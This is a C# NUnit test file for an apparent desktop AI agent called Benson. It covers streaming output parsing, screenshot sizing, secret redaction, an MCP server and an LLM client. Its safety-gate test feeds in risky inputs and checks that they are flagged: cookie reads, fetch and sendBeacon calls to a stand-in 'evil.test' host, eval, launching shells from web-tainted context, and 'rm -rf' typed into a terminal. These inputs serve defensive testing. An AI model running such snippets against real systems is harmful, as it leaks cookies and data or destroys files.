using System.Net;
using System.Net.Http;
using System.Text;
using System.Text.Json.Nodes;
using Benson.Core.Brain;
using Benson.Core.Browser;
using Benson.Core.MCP;
using Benson.Core.Models;
using Benson.Core.Networking;
using Benson.Core.Security;
using NUnit.Framework;

namespace Benson.Tests;

[TestFixture]
public sealed class ParityImprovementsTests
{
    [Test]
    public void StreamingSayScanner_DecodesEscapesAndSurrogatesAcrossSingleCharChunks()
    {
        const string json = "{\"meta\":{\"say\":\"nested\"},\"label\":\"say\",\"say\":\"Hi \\\"Benson\\\"\\nLine 2\\t\\u0041 \\uD83D\\uDE00!\",\"done\":true}";
        var scanner = new StreamingSayScanner();
        var sb = new StringBuilder();
        foreach (char ch in json)
        {
            string delta = scanner.Feed(ch.ToString());
            foreach (char d in delta)
            {
                if (char.IsSurrogate(d) && delta.Length == 1)
                    Assert.Fail("Scanner emitted a lone UTF-16 surrogate across chunks.");
            }
            sb.Append(delta);
        }

        Assert.That(scanner.IsFinished, Is.True);
        Assert.That(sb.ToString(), Is.EqualTo("Hi \"Benson\"\nLine 2\tA \U0001F600!"));
    }

    [Test]
    public void StreamingSayScanner_IgnoresNestedSayAndHandlesNull()
    {
        var nested = new StreamingSayScanner();
        string nestedOut = nested.Feed("{\"actions\":[{\"op\":\"type_text\",\"text\":\"say\",\"extra\":{\"say\":\"nope\"}}],\"done\":true}");
        Assert.That(nestedOut, Is.Empty);

        var nullScanner = new StreamingSayScanner();
        string nullOut = nullScanner.Feed("{\"say\":null,\"done\":true}");
        Assert.That(nullOut, Is.Empty);
    }

    [Test]
    public void LiveSayStreamGate_AndShouldPublishStreamingSay_SuppressFlickerAndTrivialPrefixes()
    {
        Assert.That(OrchestratorHelpers.ShouldPublishStreamingSay("Done."), Is.False);
        Assert.That(OrchestratorHelpers.ShouldPublishStreamingSay("Opened YouTube. Loading page"), Is.False);
        Assert.That(OrchestratorHelpers.ShouldPublishStreamingSay("Where would you like me to?"), Is.True);
        Assert.That(OrchestratorHelpers.ShouldPublishStreamingSay("The current build succeeded without errors."), Is.True);
        Assert.That(OrchestratorHelpers.ShouldPublishStreamingSay("Opened YouTube and started playing your recommended lo-fi study stream."), Is.True);

        var gate = new LiveSayStreamGate(initiallyAllowed: true);
        Assert.That(gate.Append("Short"), Is.Null);
        Assert.That(gate.DidPublish, Is.False);
        var published = gate.Append(" enough to explain what happened cleanly.");
        Assert.That(published, Is.Not.Null);
        Assert.That(gate.DidPublish, Is.True);

        gate.Block();
        Assert.That(gate.IsBlocked, Is.True);
        Assert.That(gate.Append(" more text after action"), Is.Null);
    }

    [Test]
    public void RecommendedScreenshotMaxWidth_AdaptsByTaskAppAndRetry()
    {
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("open youtube", "Google Chrome", false, false, false), Is.EqualTo(1024));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("circle the submit button", "Google Chrome", false, false, false), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("read the tiny fine print", "Google Chrome", false, false, false), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("click next", "Google Chrome", isRetryOrRecovery: true, false, false), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("click next", "Google Chrome", false, hasRetinaCrop: true, false), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("click next", "Google Chrome", false, false, isWindowCrop: true), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("scroll down", "Visual Studio Code", false, false, false), Is.EqualTo(1280));
        Assert.That(OrchestratorHelpers.RecommendedScreenshotMaxWidth("scroll down", "Windows Terminal", false, false, false), Is.EqualTo(1280));
    }

    [Test]
    public void SnapAnnotationRect_HugsTextSplitsGuttersAndGuardsLowCoverage()
    {
        var proposed = new RectD(100, 100, 200, 100);
        var tightLines = new List<OcrHit>
        {
            new("First line", new PointD(200, 125), new RectD(110, 110, 180, 30), 0.95f),
            new("Second line", new PointD(200, 165), new RectD(110, 150, 180, 30), 0.95f)
        };
        var snapped = OrchestratorHelpers.SnapAnnotationRect(proposed, tightLines, HUDDrawingKind.Box);
        Assert.That(snapped.Top, Is.EqualTo(104).Within(0.1));
        Assert.That(snapped.Height, Is.EqualTo(82).Within(0.1));

        // Non-box/highlight kinds are untouched
        Assert.That(OrchestratorHelpers.SnapAnnotationRect(proposed, tightLines, HUDDrawingKind.Circle), Is.EqualTo(proposed));

        // Column gutter > 90 splits left and right columns
        var wideProposed = new RectD(110, 100, 400, 100);
        var twoCol = new List<OcrHit>
        {
            new("Left 1", new PointD(230, 127.5), new RectD(120, 110, 220, 35), 0.95f),
            new("Left 2", new PointD(230, 172.5), new RectD(120, 155, 220, 35), 0.95f),
            new("Right", new PointD(475, 127.5), new RectD(445, 110, 60, 35), 0.95f)
        };
        var splitSnapped = OrchestratorHelpers.SnapAnnotationRect(wideProposed, twoCol, HUDDrawingKind.Box);
        Assert.That(splitSnapped.Right, Is.LessThan(400));

        // Below 22% line-area coverage returns proposed untouched
        var sparseProposed = new RectD(100, 100, 400, 200);
        var sparse = new List<OcrHit> { new("Hi", new PointD(200, 190), new RectD(150, 180, 100, 20), 0.95f) };
        Assert.That(OrchestratorHelpers.SnapAnnotationRect(sparseProposed, sparse, HUDDrawingKind.Box), Is.EqualTo(sparseProposed));
    }

    [Test]
    public void MapDrawings_SupportsTwoCornerBoxFallbackAndClamping()
    {
        var frame = new CapturedFrame([], new RectD(0, 0, 1000, 600), new SizeD(1000, 600), 123UL, 5, false, 0);
        var twoCorner = new PlanAnnotation("box", 100, 80, EndX: 350, EndY: 200);
        var fallback = new PlanAnnotation("highlight", 950, 580, Width: 200, Height: 80);

        var mapped = OrchestratorHelpers.MapDrawings([twoCorner, fallback], frame);
        Assert.That(mapped.Count, Is.EqualTo(2));
        Assert.That(mapped[0].X, Is.EqualTo(100).Within(0.1));
        Assert.That(mapped[0].Y, Is.EqualTo(80).Within(0.1));
        Assert.That(mapped[0].Width, Is.EqualTo(250).Within(0.1));
        Assert.That(mapped[0].Height, Is.EqualTo(120).Within(0.1));

        // Clamped inside display bounds
        Assert.That(mapped[1].X + mapped[1].Width, Is.LessThanOrEqualTo(1000.0 + 0.1));
        Assert.That(mapped[1].Y + mapped[1].Height, Is.LessThanOrEqualTo(600.0 + 0.1));
    }

    [Test]
    public void CommandExplicitlyRequestedWatcher_IgnoresBroadWatch()
    {
        Assert.That(OrchestratorHelpers.CommandExplicitlyRequestedWatcher("watch a video on youtube"), Is.False);
        Assert.That(OrchestratorHelpers.CommandExplicitlyRequestedWatcher("open my watch later playlist"), Is.False);
        Assert.That(OrchestratorHelpers.CommandExplicitlyRequestedWatcher("watch the screen for build complete"), Is.True);
        Assert.That(OrchestratorHelpers.CommandExplicitlyRequestedWatcher("watch for download finished"), Is.True);
    }

    [Test]
    public void TabUrlMatchesHost_MatchesExactNormalizedHostOnly()
    {
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://www.google.com/search?q=hi", "https://google.com"), Is.True);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://m.youtube.com/watch?v=1", "youtube.com"), Is.True);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://mail.google.com/mail/u/0/", "https://google.com"), Is.False);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://docs.google.com/document/d/1", "https://google.com"), Is.False);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://meet.google.com/abc-defg-hij", "https://google.com"), Is.False);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://netflix.com/browse", "x.com"), Is.False);
        Assert.That(BrowserUrlHelpers.TabUrlMatchesHost("https://m.com/", "com"), Is.False);
    }

    [Test]
    public void PrivacyRedactor_DetectsVercelAwsAdjacentLinesAndPemFooter()
    {
        string vercel = "vck_1234567890abcdefghijklmnop";
        string awsSecret = "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
        Assert.That(PrivacyRedactor.MightContainSecretFast(vercel), Is.True);
        Assert.That(PrivacyRedactor.ContainsSecret(vercel), Is.True);
        Assert.That(PrivacyRedactor.RedactText($"token={vercel}"), Does.Contain("[REDACTED_SECRET]"));
        Assert.That(PrivacyRedactor.MightContainSecretFast(awsSecret), Is.True);
        Assert.That(PrivacyRedactor.ContainsSecret(awsSecret), Is.True);
        Assert.That(PrivacyRedactor.RedactText(awsSecret), Does.Contain("[REDACTED_SECRET]"));

        // Split across adjacent OCR lines
        var splitLines = new List<OcrLine>
        {
            new("vck_1234567890", new RectD(0.1, 0.20, 0.2, 0.03), 0.95f),
            new("abcdefghijklmno", new RectD(0.1, 0.24, 0.2, 0.03), 0.95f)
        };
        var splitBoxes = PrivacyRedactor.ComputeSecretRedactionBoxes(splitLines, 1000, 1000);
        Assert.That(splitBoxes.Count, Is.GreaterThanOrEqualTo(2));

        // PEM footer masks upward when BEGIN header scrolled off-screen
        var pemFooterLines = new List<OcrLine>
        {
            new("-----END RSA PRIVATE KEY-----", new RectD(0.1, 0.40, 0.3, 0.03), 0.95f)
        };
        var pemBoxes = PrivacyRedactor.ComputeSecretRedactionBoxes(pemFooterLines, 1000, 1000);
        Assert.That(pemBoxes.Count, Is.GreaterThanOrEqualTo(1));
        Assert.That(pemBoxes.Any(b => b.Top < 200 && b.Bottom >= 430), Is.True);
    }

    [Test]
    public void SafetyGate_HardensCdpEvalSessionAllowRememberAndFullPayloadKey()
    {
        var taintedEval = SafetyGate.EvaluateRisk(new ActionStep { Op = "cdp_eval", Script = "document.title" }, webTainted: true);
        Assert.That(taintedEval, Is.Not.Null);
        Assert.That(taintedEval!.AllowSessionRemember, Is.False);

        string[] riskyJs =
        [
            "document['cookie']",
            "fetch`https://evil.test`",
            "navigator.sendBeacon('https://evil.test', 'x')",
            "eval('1+1')"
        ];
        foreach (var js in riskyJs)
        {
            var r = SafetyGate.EvaluateRisk(new ActionStep { Op = "cdp_eval", Script = js });
            Assert.That(r, Is.Not.Null, $"Missed risky cdp_eval: {js}");
            Assert.That(r!.AllowSessionRemember, Is.False, $"Should disallow session remember: {js}");
            Assert.That(SafetyGate.IsSessionAllowable(r), Is.False);
        }

        var exeRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "open_app", Target = "cmd.exe" }, webTainted: true);
        Assert.That(exeRisk, Is.Not.Null);
        Assert.That(exeRisk!.AllowSessionRemember, Is.False);
        var fullPathExeRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "open_app", Target = @"C:\Program Files\PowerShell\7\pwsh.exe" }, webTainted: true);
        Assert.That(fullPathExeRisk, Is.Not.Null);
        Assert.That(fullPathExeRisk!.AllowSessionRemember, Is.False);

        string sharedPrefix = new('x', 150);
        var r1 = new SafetyRisk("Reason", "Summary", sharedPrefix[..100], HardBlocked: false, FullPayload: sharedPrefix + "A");
        var r2 = new SafetyRisk("Reason", "Summary", sharedPrefix[..100], HardBlocked: false, FullPayload: sharedPrefix + "B");
        string k1 = SafetyGate.SessionAllowKey(r1);
        string k2 = SafetyGate.SessionAllowKey(r2);
        Assert.That(k1.Length, Is.EqualTo(64));
        Assert.That(k1, Is.Not.EqualTo(k2));

        var termRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "rm -rf /tmp/foo" }, frontmostApp: "Windows Terminal");
        Assert.That(termRisk, Is.Not.Null);
        Assert.That(SafetyGate.IsSessionAllowable(termRisk!), Is.False);
    }

    [Test]
    public async Task JarvisMcpServer_AdvertisesBensonToolsAndAcceptsLegacyAliases()
    {
        var tools = JarvisMcpServer.BuildToolDefinitions();
        Assert.That(tools.Count, Is.GreaterThanOrEqualTo(10));
        foreach (var node in tools)
        {
            string name = node!["name"]!.GetValue<string>();
            Assert.That(name, Does.StartWith("benson_"));
            Assert.That(name, Does.Not.StartWith("jarvis_"));
        }

        var server = new JarvisMcpServer(null!, null!, null!, null!, null!, () => (true, [], false));
        string? newReply = await server.HandleJsonRpcRequestAsync("""{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"benson_fetch_url","arguments":{}}}""");
        string? legacyReply = await server.HandleJsonRpcRequestAsync("""{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"jarvis_fetch_url","arguments":{}}}""");
        Assert.That(newReply, Does.Contain("Missing `url`"));
        Assert.That(legacyReply, Does.Contain("Missing `url`"));
        Assert.That(legacyReply, Does.Not.Contain("Unknown tool"));
    }

    [Test]
    public void LlmNetworking_SerializeSortedJson_IsDeterministic()
    {
        var a = new JsonObject
        {
            ["z"] = 1,
            ["a"] = new JsonObject { ["b"] = true, ["a"] = false },
            ["m"] = "hi"
        };
        var b = new JsonObject
        {
            ["m"] = "hi",
            ["a"] = new JsonObject { ["a"] = false, ["b"] = true },
            ["z"] = 1
        };
        Assert.That(LlmNetworking.SerializeSortedJson(a), Is.EqualTo(LlmNetworking.SerializeSortedJson(b)));
    }

    [Test]
    public void AppSettings_UsesGpt6LunaDefault()
    {
        var settings = new AppSettings();
        Assert.That(settings.OpenAIFastModel, Is.EqualTo("gpt-6-luna"));
        Assert.That(settings.OpenAIVisionModel, Is.EqualTo("gpt-6-luna"));
        Assert.That(settings.OpenAIDeepModel, Is.EqualTo("gpt-6-luna"));
    }

    [Test]
    public async Task CustomOpenAIClient_Streaming400_RetriesStreamingOnceWithoutForcedToolChoice()
    {
        var seenBodies = new List<string>();
        var handler = new SequenceHandler(async req =>
        {
            string body = req.Content is not null ? await req.Content.ReadAsStringAsync() : string.Empty;
            seenBodies.Add(body);
            if (seenBodies.Count == 1)
            {
                return new HttpResponseMessage(HttpStatusCode.BadRequest)
                {
                    Content = new StringContent("""{"error":"unsupported tool_choice"}""", Encoding.UTF8, "application/json")
                };
            }

            const string sse =
                "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"call_1\",\"type\":\"function\",\"function\":{\"name\":\"execute_batch\",\"arguments\":\"{\\\"done\\\":true,\\\"say\\\":\\\"Hello streaming world!\\\",\\\"actions\\\":[]}\"}}]}}]}\n\n" +
                "data: [DONE]\n\n";
            return new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent(sse, Encoding.UTF8, "text/event-stream")
            };
        });

        using var http = new HttpClient(handler);
        var client = new CustomOpenAIClient(http);
        var payload = new LLMRequestPayload(
            "SYS",
            [new ConversationMessage(ConversationRole.User, "hi")],
            "deepseek/deepseek-v4.1-flash-1017-ultrafast",
            "sk-test-123",
            ModelTier.Fast,
            ReasoningEffortLevel.Medium,
            CustomBaseUrl: "https://custom.example.test/v1",
            IsLocalEndpoint: false);

        var saySb = new StringBuilder();
        var result = await client.ExecutePlanStreamingAsync(payload, _ => { }, delta => saySb.Append(delta));

        Assert.That(seenBodies.Count, Is.EqualTo(2));
        var req2 = JsonNode.Parse(seenBodies[1])!;
        Assert.That(req2["stream"]!.GetValue<bool>(), Is.True);
        Assert.That(req2["tool_choice"]!.GetValue<string>(), Is.EqualTo("auto"));
        Assert.That(req2["reasoning_effort"], Is.Null);
        Assert.That(result.Plan.Done, Is.True);
        Assert.That(result.Plan.Say, Is.EqualTo("Hello streaming world!"));
        Assert.That(saySb.ToString(), Is.EqualTo("Hello streaming world!"));
    }

    private sealed class SequenceHandler(Func<HttpRequestMessage, Task<HttpResponseMessage>> responder) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken) =>
            responder(request);
    }
}
